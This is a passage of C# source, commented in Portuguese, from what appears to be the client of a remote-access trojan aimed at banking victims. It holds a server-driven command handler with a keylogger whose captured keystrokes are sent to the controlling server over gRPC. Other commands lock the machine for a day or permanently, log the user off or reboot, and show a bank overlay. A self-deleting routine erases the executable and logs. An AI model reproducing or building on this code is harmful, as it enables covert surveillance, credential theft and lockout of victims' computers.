                        case "SELECT_MONITOR_4":
                            // Selecionar monitor
                            if (int.TryParse(cmd.Type.Split('_').Last(), out var monitorIdx))
                            {
                                currentMonitor = monitorIdx;
                                Console.WriteLine($"  >> [TOOL] Monitor {monitorIdx + 1} selecionado");
                            }
                            break;
                        // ================================================================

                        case "STOP":
                            Console.WriteLine("Servidor solicitou parada do streaming.");
                            cts.Cancel();
                            return;
                    }
                }
            }
            catch (OperationCanceledException)
            {
            }
        }, cts.Token);

        await Task.WhenAll(sendTask, receiveTask, monitorTask);

        // Limpar overlays
        try
        {
            lockOverlay?.SetLocked(false);
            lockOverlay?.Close();
        }
        catch { }

        try
        {
            CloseBankOverlay();
        }
        catch { }

        Console.WriteLine("Cliente finalizado.");
    }

    // ========== HANDLERS DE CONTROLE DIVERSOS ==========
    static void HandleControlCommand(int code, ScreenLockOverlay lockOverlay, ref bool screenLocked, ref bool keyboardEnabled, ref bool mouseEnabled)
    {
        try
        {
            switch (code)
            {
                case 0: // Mostrar cursor
                    Console.WriteLine("  >> [CONTROL] Mostrar cursor remoto");
                    ShowCursor(true);
                    break;

                case 1: // Esconder cursor
                    Console.WriteLine("  >> [CONTROL] Esconder cursor remoto");
                    ShowCursor(false);
                    break;

                case 7: // Ativar keylogger
                    Console.WriteLine("  >> [CONTROL] Ativar keylogger");
                    // Iniciar captura de teclado
                    StartKeyLogger();
                    break;

                case 8: // Desativar keylogger + enviar dados
                    Console.WriteLine("  >> [CONTROL] Desativar keylogger e enviar dados");
                    StopKeyLogger();
                    break;

                case 9: // Permitir movimento de mouse
                    Console.WriteLine("  >> [CONTROL] Permitir movimento de mouse");
                    mouseEnabled = true;
                    break;

                case 10: // Bloquear movimento de mouse
                    Console.WriteLine("  >> [CONTROL] Bloquear movimento de mouse");
                    mouseEnabled = false;
                    break;

                case 11: // Bloquear por dia
                    Console.WriteLine("  >> [CONTROL] Bloquear PC por 24 horas");
                    CreateDayBlockFile();
                    if (lockOverlay != null)
                    {
                        screenLocked = true;
                        lockOverlay.SetLocked(true);
                        keyboardEnabled = false;
                        mouseEnabled = false;
                    }
                    break;

                case 12: // Bloquear total
                    Console.WriteLine("  >> [CONTROL] Bloquear PC permanentemente");
                    CreateTotalBlockFile();
                    if (lockOverlay != null)
                    {
                        screenLocked = true;
                        lockOverlay.SetLocked(true);
                        keyboardEnabled = false;
                        mouseEnabled = false;
                    }
                    break;

                case 13: // Deslogar Windows
                    Console.WriteLine("  >> [CONTROL] Deslogar Windows");
                    LogoffWindows();
                    break;

                case 14: // Reiniciar sessão
                    Console.WriteLine("  >> [CONTROL] Reiniciar sessão");
                    RestartSession();
                    break;

                case 15: // Desconectar e limpar
                    Console.WriteLine("  >> [CONTROL] Desconectar e limpar");
                    DisconnectAndClean();
                    break;

                default:
                    Console.WriteLine($"  >> [CONTROL] Código desconhecido: {code}");
                    break;
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine($"  >> [CONTROL] Erro ao processar comando {code}: {ex.Message}");
        }
    }

    // Mostrar/esconder cursor
    static void ShowCursor(bool show)
    {
        try
        {
            if (show)
            {
                while (System.Windows.Forms.Cursor.Current?.Equals(System.Windows.Forms.Cursors.Default) == false)
                {
                    System.Windows.Forms.Cursor.Show();
                    Thread.Sleep(10);
                }
            }
            else
            {
                System.Windows.Forms.Cursor.Hide();
            }
        }
        catch { }
    }

    // ========== KEYLOGGER (usando GetAsyncKeyState simples - funciona em VMs) ==========
    static SimpleKeylogger? _keylogger = null;

    static void StartKeyLogger()
    {
        try
        {
            // Usar SimpleKeylogger em vez de KeyboardHook
            if (_keylogger == null)
            {
                _keylogger = new SimpleKeylogger();
            }

            _keylogger.ClearBuffer();
            _keylogger.StartLogging();
            Console.WriteLine("[KEYLOG] ✓ Captura de teclado ativada - aguardando digitação");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[KEYLOG] ERRO ao ativar: {ex.Message}");
        }
    }

    static void StopKeyLogger()
    {
        try
        {
            if (_keylogger == null)
            {
                Console.WriteLine("[KEYLOG] Keylogger não foi inicializado");
                return;
            }

            string capturedText = _keylogger.StopAndGetText();
            Console.WriteLine($"[KEYLOG] ✓ Captura parada - {capturedText.Length} caracteres capturados");

            if (capturedText.Length > 0)
            {
                Console.WriteLine("[KEYLOG] Texto capturado:");
                Console.WriteLine("─────────────────────────────────────");
                Console.WriteLine(capturedText);
                Console.WriteLine("─────────────────────────────────────");

                // Enviar dados capturados ao servidor via gRPC
                SendKeylogDataToServer(capturedText);
            }
            else
            {
                Console.WriteLine("[KEYLOG] Nenhum caractere foi capturado");
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[KEYLOG] ERRO ao parar: {ex.Message}");
        }
    }

    // Enviar dados do keylogger ao servidor
    static async void SendKeylogDataToServer(string capturedText)
    {
        try
        {
            Console.WriteLine($"[KEYLOG-SEND] Tentando enviar {capturedText.Length} caracteres...");
            
            if (_grpcStreamWriter == null)
            {
                Console.WriteLine("[KEYLOG-SEND] ERRO: Sem conexão com servidor (gRPC stream null)");
                return;
            }

            Console.WriteLine($"[KEYLOG-SEND] Criando frame KEYLOG_DATA com {capturedText.Length} bytes");
            // Enviar cada caractere/linha como frame especial com tipo KEYLOG
            await _grpcStreamWriter.WriteAsync(new ScreenFrame
            {
                PcName = "KEYLOG_DATA",
                ImageData = Google.Protobuf.ByteString.CopyFromUtf8(capturedText),
                Width = 0,
                Height = 0,
                MonitorIndex = 0,
                MonitorsCount = 0,
                Timestamp = DateTimeOffset.UtcNow.ToUnixTimeMilliseconds(),
                Ip = "KEYLOG",
                Mac = "KEYLOG",
                Antivirus = "KEYLOG",
                Country = "KEYLOG"
            });

            Console.WriteLine($"[KEYLOG-SEND] ✓ Frame KEYLOG_DATA enviado com sucesso");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[KEYLOG-SEND] ERRO ao enviar: {ex.Message}\n{ex.StackTrace}");
        }
    }

    // Criar arquivo de bloqueio por dia
    static void CreateDayBlockFile()
    {
        try
        {
            string blockFile = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, $"{DateTime.Now:ddMMyyyy}.ini");
            File.WriteAllText(blockFile, "BLOCKED");
            Console.WriteLine($"[BLOCK] Arquivo de bloqueio criado: {blockFile}");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[BLOCK] Erro ao criar arquivo: {ex.Message}");
        }
    }

    // Criar arquivo de bloqueio total
    static void CreateTotalBlockFile()
    {
        try
        {
            string blockFile = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "BL-0.ini");
            File.WriteAllText(blockFile, "TOTAL_BLOCK");
            Console.WriteLine($"[BLOCK] Arquivo de bloqueio total criado: {blockFile}");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[BLOCK] Erro ao criar arquivo: {ex.Message}");
        }
    }

    // Deslogar Windows
    static void LogoffWindows()
    {
        try
        {
            // Usar WinAPI para deslogar
            ProcessStartInfo psi = new ProcessStartInfo("shutdown", "/l");
            psi.UseShellExecute = true;
            psi.CreateNoWindow = true;
            Process.Start(psi);
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[SYSTEM] Erro ao deslogar: {ex.Message}");
        }
    }

    // Reiniciar sessão
    static void RestartSession()
    {
        try
        {
            ProcessStartInfo psi = new ProcessStartInfo("shutdown", "/r");
            psi.UseShellExecute = true;
            psi.CreateNoWindow = true;
            Process.Start(psi);
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[SYSTEM] Erro ao reiniciar: {ex.Message}");
        }
    }

    // Desconectar e limpar
    static void DisconnectAndClean()
    {
        try
        {
            Console.WriteLine("[SYSTEM] Desconectando e limpando arquivos...");
            
            // Remover arquivo executável
            string exePath = System.Reflection.Assembly.GetExecutingAssembly().Location;
            if (File.Exists(exePath))
            {
                File.Delete(exePath);
                Console.WriteLine("[SYSTEM] Arquivo principal deletado");
            }
            
            // Limpar logs e cache
            string appDir = AppDomain.CurrentDomain.BaseDirectory;
            foreach (var file in Directory.GetFiles(appDir, "*.log"))
            {
                File.Delete(file);
            }
            
            Console.WriteLine("[SYSTEM] Limpeza concluída");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[SYSTEM] Erro ao limpar: {ex.Message}");
        }
    }

    // ========== MENSAGENS DO SERVIDOR ==========
    static void HandleMessageCommand(string message)
    {
        try
        {
            Console.WriteLine($"[MESSAGE] Recebido: {message}");

            // Mostrar MessageBox em thread UI (se houver form aberta)
            if (Application.OpenForms.Count > 0)
            {
                var form = Application.OpenForms[0];
                if (form != null)
                {
                    form.Invoke((Action)(() =>
                    {
                        MessageBox.Show(message, "📨 Mensagem do Servidor",
                            MessageBoxButtons.OK, MessageBoxIcon.Information);
                    }));
                }
            }
            else
            {
                // Se não houver forms, tentar criar um simples
                MessageBox.Show(message, "📨 Mensagem do Servidor",
                    MessageBoxButtons.OK, MessageBoxIcon.Information);
            }

            Console.WriteLine("[MESSAGE] ✓ Mensagem exibida com sucesso");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[MESSAGE] ERRO ao mostrar: {ex.Message}");
        }
    }
}
